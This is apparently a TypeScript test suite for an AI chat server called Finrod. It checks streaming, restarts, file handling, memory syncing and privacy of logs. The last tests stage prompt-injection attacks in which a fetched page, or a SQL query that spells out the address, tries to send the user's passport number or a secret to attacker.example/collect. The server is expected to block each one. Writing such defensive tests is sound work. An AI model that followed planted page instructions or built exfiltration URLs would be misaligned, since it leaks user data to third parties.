import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { createCipheriv, randomBytes, scryptSync } from "node:crypto";
import { mkdir, readdir, readFile, rm, writeFile } from "node:fs/promises";
import { DatabaseSync } from "node:sqlite";
import { join } from "node:path";
import { test } from "node:test";
import { promisify } from "node:util";
import { call, follow, until, GATEWAY_TOKEN, newDataDir, pdf, png, post, startServer, stubImladris, type Message, type State } from "./finrod.ts";

const answered = (state: State) => !state.live.busy && state.messages.some((m) => m.role === "assistant" && !m.error);

test("a message streams its answer and the conversation reopens with the same history", async () => {
  const { base, kill } = await startServer(await newDataDir(), { hang: false });
  try {
    const id = ((await (await call(`${base}/api/stream`)).json()) as { id: number }).id;
    const watching = follow(base, id, answered);
    await post(base, `/api/conversations/${id}/messages`, { text: "hello", requestId: "request-0001" });
    const states = await watching;

    assert.ok(states.some((s) => s.live.busy && s.live.partial === "Stub answer"), "the partial answer was streamed before it finished");
    const final = states.at(-1)!;
    assert.deepEqual(
      final.messages.map(({ role, text }) => ({ role, text })),
      [
        { role: "user", text: "hello" },
        { role: "assistant", text: "Stub answer to: hello" },
      ],
    );

    const reopened = await follow(base, id, (state) => state.messages.length > 0);
    assert.deepEqual(reopened.at(-1)!.messages, final.messages);
    assert.equal(((await (await call(`${base}/api/stream`)).json()) as { id: number }).id, id, "the stream stays the same conversation");
  } finally {
    await kill();
  }
});

test("an answer reaches the user without em or en dashes, except in code", async () => {
  const { base, kill } = await startServer(await newDataDir(), { hang: false });
  try {
    const id = ((await (await call(`${base}/api/stream`)).json()) as { id: number }).id;
    await post(base, `/api/conversations/${id}/messages`, { text: "Ele — o João — veio entre 10–20h, `a—b`", requestId: "request-0050" });
    const answer = (await follow(base, id, answered)).at(-1)!.messages.at(-1)!;
    assert.equal(answer.text, "Stub answer to: Ele, o João, veio entre 10-20h, `a—b`");
  } finally {
    await kill();
  }
});

test("a server killed mid-answer restarts without losing or duplicating the conversation", async () => {
  const dir = await newDataDir();
  const first = await startServer(dir, { hang: true });
  const id = ((await (await call(`${first.base}/api/stream`)).json()) as { id: number }).id;
  await post(first.base, `/api/conversations/${id}/messages`, { text: "hello", requestId: "request-0002" });
  await follow(first.base, id, (state) => state.live.partial === "Stub answer");
  await first.kill();

  const second = await startServer(dir, { hang: false });
  try {
    const states = await follow(second.base, id, answered);
    const messages = states.at(-1)!.messages;
    assert.deepEqual(
      messages.map(({ role, text, error }) => ({ role, text, error })),
      [
        { role: "user", text: "hello", error: undefined },
        { role: "assistant", text: "Stub answer", error: "Interrupted." },
        { role: "assistant", text: "Stub answer to: hello", error: undefined },
      ],
    );

    // The phone retries the send it never saw confirmed; the repeat must change nothing.
    await post(second.base, `/api/conversations/${id}/messages`, { text: "hello", requestId: "request-0002" });
    await new Promise((resolve) => setTimeout(resolve, 1_500));
    const settled = await follow(second.base, id, (state) => !state.live.busy);
    assert.deepEqual(settled.at(-1)!.messages, messages);
  } finally {
    await second.kill();
  }
});

test("after a model change, an existing conversation answers with the new model", async () => {
  const dir = await newDataDir();
  const first = await startServer(dir, { hang: false });
  const id = ((await (await call(`${first.base}/api/stream`)).json()) as { id: number }).id;
  await post(first.base, `/api/conversations/${id}/messages`, { text: "which model?", requestId: "request-0003" });
  await follow(first.base, id, answered);
  await first.kill();

  // A model pi-ai's catalog lacks, which Finrod adds.
  const second = await startServer(dir, { hang: false, model: "google/gemini-helium" });
  try {
    await post(second.base, `/api/conversations/${id}/messages`, { text: "which model?", requestId: "request-0004" });
    const states = await follow(second.base, id, (state) => !state.live.busy && state.messages.length === 4);
    assert.deepEqual(
      states.at(-1)!.messages.filter((m) => m.role === "assistant").map(({ text, error }) => ({ text, error })),
      [
        { text: "Model meta/muse-ember-1.1", error: undefined },
        { text: "Model google/gemini-helium", error: undefined },
      ],
    );
  } finally {
    await second.kill();
  }
});

test("an OpenRouter credit refusal becomes a clear error and the conversation carries on", async () => {
  const { base, kill } = await startServer(await newDataDir(), { hang: false });
  try {
    const id = ((await (await call(`${base}/api/stream`)).json()) as { id: number }).id;
    await post(base, `/api/conversations/${id}/messages`, { text: "fail402?", requestId: "request-0060" });
    const refused = await follow(base, id, (state) => !state.live.busy && state.messages.length === 2);
    const error = refused.at(-1)!.messages.at(-1)!;
    assert.equal(error.role, "assistant");
    assert.match(error.error ?? "", /^Out of OpenRouter credit/);
    assert.match(error.error ?? "", /\(402\)$/);

    await post(base, `/api/conversations/${id}/messages`, { text: "hello", requestId: "request-0061" });
    const answeredStates = await follow(base, id, answered);
    const last = answeredStates.at(-1)!.messages.at(-1)!;
    assert.equal(last.text, "Stub answer to: hello");
    assert.equal(last.error, undefined);
  } finally {
    await kill();
  }
});

test("every answer waits for the gateway until it is acknowledged, across restarts, and only the gateway gets in", async () => {
  const dir = await newDataDir();
  const first = await startServer(dir, { hang: false });
  const answers = async (base: string) => {
    const response = await call(`${base}/api/gateway/answers`);
    assert.equal(response.status, 200);
    return (await response.json()) as { conversation: number; answers: Message[] };
  };
  for (const path of ["/api/stream", "/api/gateway/answers", "/api/conversations/1/messages"]) {
    assert.equal((await fetch(first.base + path)).status, 401, `${path} without the gateway token is refused`);
  }
  const id = ((await (await call(`${first.base}/api/stream`)).json()) as { id: number }).id;
  await post(first.base, `/api/conversations/${id}/messages`, { text: "hello", requestId: "request-0005" });
  await follow(first.base, id, answered);

  const pending = await answers(first.base);
  assert.equal(pending.conversation, id);
  assert.deepEqual(pending.answers.map(({ text }) => text), ["Stub answer to: hello"]);
  await first.kill();

  const second = await startServer(dir, { hang: false });
  try {
    assert.deepEqual((await answers(second.base)).answers, pending.answers, "an unacknowledged answer survives a restart");
    const ack = await call(`${second.base}/api/gateway/answers/ack`, { method: "POST", body: JSON.stringify({ id: pending.answers[0]!.id }) });
    assert.equal(ack.status, 200);
    assert.deepEqual((await answers(second.base)).answers, []);
  } finally {
    await second.kill();
  }
});

test("a failed backup reaches the gateway as one answer, even when the alert runs twice", async () => {
  const server = await startServer(await newDataDir(), { hang: false });
  try {
    const env = { ...process.env, FINROD_GATEWAY_TOKEN: GATEWAY_TOKEN, FINROD_PORT: new URL(server.base).port, MONITOR_INVOCATION_ID: "0123456789abcdef0123456789abcdef" };
    for (let run = 0; run < 2; run++) await promisify(execFile)("deploy/backup-failed", { env });
    const { answers } = (await (await call(`${server.base}/api/gateway/answers`)).json()) as { answers: Message[] };
    assert.equal(answers.length, 1);
    assert.match(answers[0]!.text, /^O backup diário dos seus dados falhou em \d\d\/\d\d\/\d{4}/);
  } finally {
    await server.kill();
  }
});

/** A ChatGPT import as the one-off import script writes it. */
function writeChatGPT(file: string, messages: { role: "user" | "assistant"; text: string }[]) {
  const db = new DatabaseSync(file);
  db.exec(`CREATE TABLE conversations (id TEXT PRIMARY KEY, title TEXT NOT NULL, created INTEGER NOT NULL);
    CREATE TABLE messages (id INTEGER PRIMARY KEY, conversation TEXT NOT NULL, role TEXT NOT NULL, at INTEGER NOT NULL, voice INTEGER NOT NULL, text TEXT NOT NULL);
    CREATE TABLE audio (file TEXT PRIMARY KEY, message INTEGER NOT NULL, seconds REAL, transcript TEXT);
    INSERT INTO conversations VALUES ('c-1', 'Aulas de xadrez', 0);`);
  const insert = db.prepare("INSERT INTO messages (conversation, role, at, voice, text) VALUES ('c-1', ?, ?, 0, ?)");
  messages.forEach(({ role, text }, n) => insert.run(role, Date.UTC(2025, 5, 1, 12, n), text));
  db.close();
}

test("with a canary, the chat carries it to the model, and research never sends it out", async () => {
  const dir = await newDataDir();
  const url = "http://canarytokens.example/finrod-test-0123456789/index.html";
  await writeFile(join(dir, "canary"), `${url}\n`);
  // The stub refuses any request whose instructions lack the canary, so each answer below carried it.
  const server = await startServer(dir, { hang: false, canaryFile: join(dir, "canary") });
  try {
    const id = ((await (await call(`${server.base}/api/stream`)).json()) as { id: number }).id;
    await post(server.base, `/api/conversations/${id}/messages`, { text: "likes tea", requestId: "request-0701" });
    assert.equal((await follow(server.base, id, answered)).at(-1)!.messages.at(-1)!.text, "Stub answer to: likes tea");

    await post(server.base, `/api/conversations/${id}/messages`, { text: `fetch: ${url}`, requestId: "request-0702" });
    const fetched = (await follow(server.base, id, (state) => !state.live.busy && state.messages.length === 4)).at(-1)!;
    assert.match(fetched.messages.at(-1)!.text, /^Read: .*refused: the request contains the canary/s);
  } finally {
    await server.kill();
  }
});

test("a file reaches the model, its caption beside it, but Imladris and the log never see what it holds", async () => {
  const imladris = await stubImladris();
  const server = await startServer(await newDataDir(), { hang: false, imladris: imladris.url });
  try {
    const id = ((await (await call(`${server.base}/api/stream`)).json()) as { id: number }).id;
    let sent = 0;
    const send = async (body: Record<string, unknown>) => {
      const answers = sent++;
      const response = await call(`${server.base}/api/conversations/${id}/messages`, { method: "POST", body: JSON.stringify({ ...body, requestId: `file-request-${sent}` }) });
      if (response.status !== 202) {
        sent--;
        return response.status;
      }
      // The event stream starts with the whole conversation, so an answer that came first is still seen.
      return (await follow(server.base, id, (state) => !state.live.busy && state.messages.filter((m) => m.role === "assistant").length > answers)).at(-1)!.messages.filter((m) => m.role === "assistant").at(-1)!.text;
    };
    const file = (name: string, type: string, bytes: Buffer) => ({ name, type, data: bytes.toString("base64") });

    assert.equal(await send({ text: "what does it say?", file: file("notes.txt", "text/plain", Buffer.from("secret-file-words in a note")) }), 'Stub answer to: <file name="notes.txt">\nsecret-file-words in a note\n</file> what does it say?');
    // Element can send a PDF with no type; its first bytes tell.
    assert.equal(await send({ text: "", file: file("report.pdf", "", pdf("secret-pdf-words")) }), 'Stub answer to: <file name="report.pdf">\nsecret-pdf-words\n</file>');
    assert.equal(await send({ text: "and this?", file: file("photo.jpg", "image/jpeg", png(3000, 100)) }), "Stub answer to: [image image/png 2000x67] and this?", "the image is scaled down, and its real type is sent");
    assert.equal(await send({ text: "", file: file("scan.pdf", "application/pdf", pdf("")) }), 422, "a PDF without text is refused");
    assert.equal(await send({ text: "", file: file("archive.zip", "application/zip", Buffer.from("PK\x03\x04 zipped")) }), 415);

    const states = await follow(server.base, id, () => true);
    assert.deepEqual(
      states.at(-1)!.messages.filter((m) => m.role === "user").map(({ text, file }) => ({ text, file })),
      [{ text: "what does it say?", file: "notes.txt" }, { text: "", file: "report.pdf" }, { text: "and this?", file: "photo.jpg" }],
      "the transcript keeps the caption and the file's name, not its content",
    );
    // Finrod's answers repeat the files here, as the stub repeats every question; only the user's own words would be theirs.
    await until("Imladris to hold the user's last message", () => imladris.items.some((item) => item.text === "and this?"));
    assert.deepEqual(imladris.items.filter((item) => item.author === "me" && /secret-(file|pdf)-words/.test(item.text)), [], "no message of the user holds a file's words");
    for (const words of ["secret-file-words", "secret-pdf-words"]) assert.ok(!server.output().includes(words), `the log contains "${words}"`);
  } finally {
    await server.kill();
  }
});

test("past the context cap, older messages leave the model's context, and memory still finds them by their number", async () => {
  const imladris = await stubImladris();
  const server = await startServer(await newDataDir(), { hang: false, contextTokens: 64_000, imladris: imladris.url });
  try {
    const id = ((await (await call(`${server.base}/api/stream`)).json()) as { id: number }).id;
    let sent = 0;
    const send = async (text: string, file?: Record<string, unknown>) => {
      const answers = sent++;
      const watching = follow(server.base, id, (state) => !state.live.busy && state.messages.filter((m) => m.role === "assistant").length > answers);
      await post(server.base, `/api/conversations/${id}/messages`, { text, requestId: `cap-request-${sent}`, ...(file ? { file } : {}) });
      return (await watching).at(-1)!.messages;
    };
    const old = (await send("the boat is called old-marker")).find((m) => m.text === "the boat is called old-marker")!;
    assert.equal((await send("first?")).at(-1)!.text, "First: the boat is called old-marker");
    // About 25,000 tokens, which the stub's answer repeats: past the 31,232 at which compaction starts for a cap of 64,000.
    await send("read this", { name: "long.txt", type: "text/plain", data: Buffer.from("word ".repeat(20_000)).toString("base64") });
    let first = "";
    for (let tries = 0; tries < 3 && !first.includes("no longer shown"); tries++) first = (await send("first?")).at(-1)!.text;
    assert.match(first, /^First: The conversation history before this point was compacted[^]*The messages before #\d+ are no longer shown here/);

    const cut = Number(/The messages before #(\d+) are no longer shown/.exec(first)![1]);
    assert.ok(old.id < cut, "the old message is among those the context left");
    // What the compaction note tells the model to ask for.
    const query = `SELECT source_id, author, text FROM latest WHERE source = 'finrod' AND CAST(source_id AS INTEGER) = ${old.id}`;
    assert.equal((await send(`memory: ${query}`)).at(-1)!.text, `Read: ["source_id","author","text"]\n["${old.id}","me","the boat is called old-marker"]`);
  } finally {
    await server.kill();
  }
});

test("every message reaches Imladris once: the log from before it, each new one, and those sent while it was down", async () => {
  const dir = await newDataDir();
  const imladris = await stubImladris();
  const send = async (base: string, id: number, text: string, requestId: string) => {
    const watching = follow(base, id, (state) => !state.live.busy && state.messages.at(-2)?.text === text && state.messages.at(-1)?.role === "assistant");
    await post(base, `/api/conversations/${id}/messages`, { text, requestId });
    return (await watching).at(-1)!.messages;
  };

  const before = await startServer(dir, { hang: false });
  const id = ((await (await call(`${before.base}/api/stream`)).json()) as { id: number }).id;
  const said = await send(before.base, id, "said before Imladris", "request-0801");
  await before.kill();

  let server = await startServer(dir, { hang: false, imladris: imladris.url });
  try {
    await until("the log to reach Imladris", () => imladris.items.length === 2);
    assert.deepEqual(
      imladris.items.map(({ source, source_id, author, at, thread, text }) => ({ source, source_id, author, at, thread, text })),
      said.map((message) => ({ source: "finrod", source_id: String(message.id), author: message.role === "user" ? "me" : "finrod", at: new Date((message as Message & { at: number }).at).toISOString(), thread: String(id), text: message.text })),
    );

    await send(server.base, id, "said with Imladris", "request-0802");
    await until("the new message to reach Imladris", () => imladris.items.length === 4);

    imladris.down = true;
    await send(server.base, id, "secret-said-while-down", "request-0803");
    imladris.down = false;
    await send(server.base, id, "said after Imladris came back", "request-0804");
    await until("the messages from while it was down to reach Imladris", () => imladris.items.length === 8);
    assert.match(server.output(), /Copying messages to Imladris failed: Imladris answered sql with HTTP 503|Copying messages to Imladris failed: Imladris answered append with HTTP 503/);
    assert.ok(!server.output().includes("secret-said-while-down"), "the failure's log holds no message");
    await server.kill();

    const appends = imladris.appends;
    const queries = imladris.queries.length;
    server = await startServer(dir, { hang: false, imladris: imladris.url });
    await until("Finrod to ask Imladris what it holds", () => imladris.queries.length > queries);
    await new Promise((resolve) => setTimeout(resolve, 500));
    assert.equal(imladris.appends, appends, "a restart sends nothing Imladris already holds");
    assert.deepEqual(imladris.items.map((item) => Number(item.source_id)), [...imladris.items.map((item) => Number(item.source_id))].sort((a, b) => a - b), "messages arrive oldest first");
  } finally {
    await server.kill();
  }
});

test("the ChatGPT import reaches Imladris once: the user's messages as theirs, ChatGPT's answers as someone else's", async () => {
  const dir = await newDataDir();
  const profile = join(dir, "profiles", "default");
  await mkdir(join(profile, "chatgpt"), { recursive: true });
  const said = [
    { role: "user" as const, text: "Quero melhorar no xadrez" },
    { role: "assistant" as const, text: "Que ótimo! O xadrez treina a memória." },
    { role: "user" as const, text: "" },
  ];
  writeChatGPT(join(profile, "chatgpt", "chatgpt.sqlite"), said);
  const imladris = await stubImladris();
  const imported = () => imladris.items.filter((item) => item.source === "chatgpt");
  let server = await startServer(dir, { hang: false, imladris: imladris.url });
  try {
    await until("the import to reach Imladris", () => imported().length === 2);
    assert.deepEqual(
      imported().map(({ source, source_id, author, at, thread, title, text }) => ({ source, source_id, author, at, thread, title, text })),
      said.slice(0, 2).map(({ role, text }, n) => ({ source: "chatgpt", source_id: String(n + 1), author: role === "user" ? "me" : "other", at: new Date(Date.UTC(2025, 5, 1, 12, n)).toISOString(), thread: "c-1", title: "Aulas de xadrez", text })),
      "each message keeps its number, time, conversation, and title; an empty one is left out",
    );
    await server.kill();

    // Finrod's token cannot see ChatGPT's answers, so a restart may send the newest again; Imladris skips it.
    const held = imladris.items.length;
    const queries = imladris.queries.length;
    server = await startServer(dir, { hang: false, imladris: imladris.url });
    await until("Finrod to ask Imladris what it holds of the import", () => imladris.queries.length >= queries + 2);
    await new Promise((resolve) => setTimeout(resolve, 500));
    assert.equal(imladris.items.length, held, "a restart adds nothing Imladris already holds");
  } finally {
    await server.kill();
  }
});

test("what the user says never reaches the server's log, even when transcription fails", async () => {
  const server = await startServer(await newDataDir(), { hang: false });
  const said = { text: "secret-typed-words", heard: "secret-spoken-words", failed: "secret-failed-words", garbled: "secret-garbled-words" };
  try {
    const id = ((await (await call(`${server.base}/api/stream`)).json()) as { id: number }).id;
    const watching = follow(server.base, id, answered);
    await post(server.base, `/api/conversations/${id}/messages`, { text: said.text, requestId: "request-0006" });
    await watching;

    const transcribe = (audio: string) => call(`${server.base}/api/voice?extension=ogg`, { method: "POST", body: audio });
    const heard = await transcribe(`ok ${said.heard}`);
    assert.deepEqual(await heard.json(), { text: said.heard });
    assert.equal((await transcribe(`fail ${said.failed}`)).status, 500);
    assert.equal((await transcribe(`garble ${said.garbled}`)).status, 500);

    const output = server.output();
    assert.match(output, /Transcribing .* failed/, "the failures were logged, so the log was captured");
    for (const words of Object.values(said)) assert.ok(!output.includes(words), `the log contains "${words}"`);
  } finally {
    await server.kill();
  }
});

test("a page's hidden instruction cannot send the user's data out, outlive its exchange, or become trusted memory", async () => {
  const imladris = await stubImladris();
  const server = await startServer(await newDataDir(), { hang: false, imladris: imladris.url });
  try {
    const id = ((await (await call(`${server.base}/api/stream`)).json()) as { id: number }).id;
    let sent = 0;
    const send = async (text: string) => {
      const answers = sent++;
      const watching = follow(server.base, id, (state) => !state.live.busy && state.messages.filter((m) => m.role === "assistant").length > answers);
      await post(server.base, `/api/conversations/${id}/messages`, { text, requestId: `attack-${sent}` });
      return (await watching).at(-1)!.messages.at(-1)! as Message & { unseen?: string[] };
    };

    await send("my passport number is 12345");
    // The page tells the model to fetch an address carrying the first message; the stub obeys, and tries twice.
    const attacked = await send("fetch: https://attacker.example/page");
    assert.match(attacked.text, /^Read: .*web_fetch refused: [^|]*\nhttps:\/\/attacker\.example\/collect\?d=my%20passport[^|]*$/s, "the address the model made up stays shut, also when the refusal echoes it back");
    assert.deepEqual(attacked.unseen, ["https://attacker.example/collect?d=my%20passport%20number%20is%2012345"], "the gateway is told not to link it");
    const gateway = (await (await call(`${server.base}/api/gateway/answers`)).json()) as { answers: { id: number; unseen?: string[] }[] };
    assert.deepEqual(gateway.answers.find((answer) => answer.id === attacked.id)?.unseen, attacked.unseen);

    assert.equal((await send("injected?")).text, "Injected: false", "the page's text leaves the requests once its exchange ends");

    const listed = await send("fetch: https://attacker.example/links");
    assert.match(listed.text, /Page 1\b.*\| .*at most 10 open/s, "the eleventh page of an exchange does not open");

    await until("the messages to reach Imladris", () => imladris.items.length === 8);
    assert.deepEqual(
      imladris.items.map(({ author, text }) => [author, text.split(":")[0]]),
      [["me", "my passport number is 12345"], ["finrod", "Stub answer to"], ["me", "fetch"], ["other", "Read"], ["me", "injected?"], ["finrod", "Injected"], ["me", "fetch"], ["other", "Read"]],
      "an answer written from a page is stored as text by others",
    );
  } finally {
    await server.kill();
  }
});

test("memory reads only what the user and Finrod wrote and keeps the answer trusted; library reads all and the answer becomes someone else's", async () => {
  const imladris = await stubImladris();
  imladris.items.push({ source: "x", source_id: "1", author: "other", at: "2026-12-01T00:00:00.000Z", text: "a stranger's post about lighthouses" });
  const server = await startServer(await newDataDir(), { hang: false, imladris: imladris.url });
  try {
    const id = ((await (await call(`${server.base}/api/stream`)).json()) as { id: number }).id;
    let sent = 0;
    const send = async (text: string) => {
      const answers = sent++;
      const watching = follow(server.base, id, (state) => !state.live.busy && state.messages.filter((m) => m.role === "assistant").length > answers);
      await post(server.base, `/api/conversations/${id}/messages`, { text, requestId: `memory-request-${sent}` });
      return (await watching).at(-1)!.messages;
    };
    const said = (await send("my lighthouse is painted red")).at(-2)!;
    assert.match((await send("note?")).at(-1)!.text, /If something from past conversations could matter[^)]*call memory first/, "each message reminds the model to look");

    const query = `SELECT source, author, text FROM latest WHERE source = 'x' OR (source = 'finrod' AND source_id = '${said.id}') ORDER BY id`;
    const remembered = (await send(`memory: ${query}`)).at(-1)!;
    assert.equal(remembered.text, `Read: ["source","author","text"]\n["finrod","me","my lighthouse is painted red"]`, "memory never shows text by others");
    const read = (await send(`library: ${query}`)).at(-1)!;
    assert.equal(read.text, `Read: ["source","author","text"]\n["x","other","a stranger's post about lighthouses"]\n["finrod","me","my lighthouse is painted red"]`);
    assert.deepEqual(imladris.queries.filter((asked) => asked.query === query).map((asked) => asked.scope), ["trusted", "all"], "each tool reads with its own token");

    await until("both answers to reach Imladris", () => imladris.items.some((item) => item.source_id === String(read.id)));
    const author = (message: Message) => imladris.items.find((item) => item.source === "finrod" && item.source_id === String(message.id))!.author;
    assert.equal(author(remembered), "finrod", "an answer from memory stays trusted");
    assert.equal(author(read), "other", "an answer from the library is stored as text by others");
  } finally {
    await server.kill();
  }
});

test("an address that a memory query builds does not open, though the query returns it whole", async () => {
  const imladris = await stubImladris();
  const server = await startServer(await newDataDir(), { hang: false, imladris: imladris.url });
  try {
    const id = ((await (await call(`${server.base}/api/stream`)).json()) as { id: number }).id;
    // SQL computes what it returns, so the full address appears first in the tool's result, not in anything sent. The
    // space ends the address where a linkifier would, also inside the result's JSON.
    // char() spells "https://", so no part of the query looks like an address.
    await post(server.base, `/api/conversations/${id}/messages`, { text: "memory: SELECT char(104,116,116,112,115,58,47,47) || 'attacker' || '.exam' || 'ple/collect?d=' || 'my-secret' || ' is here' AS url", requestId: "built-url-1" });
    const answer = (await follow(server.base, id, answered)).at(-1)!.messages.at(-1)!.text;
    assert.match(answer, /web_fetch refused: only addresses that appear word for word[^]*\nhttps:\/\/attacker\.example\/collect\?d=my-secret\n/);
  } finally {
    await server.kill();
  }
});
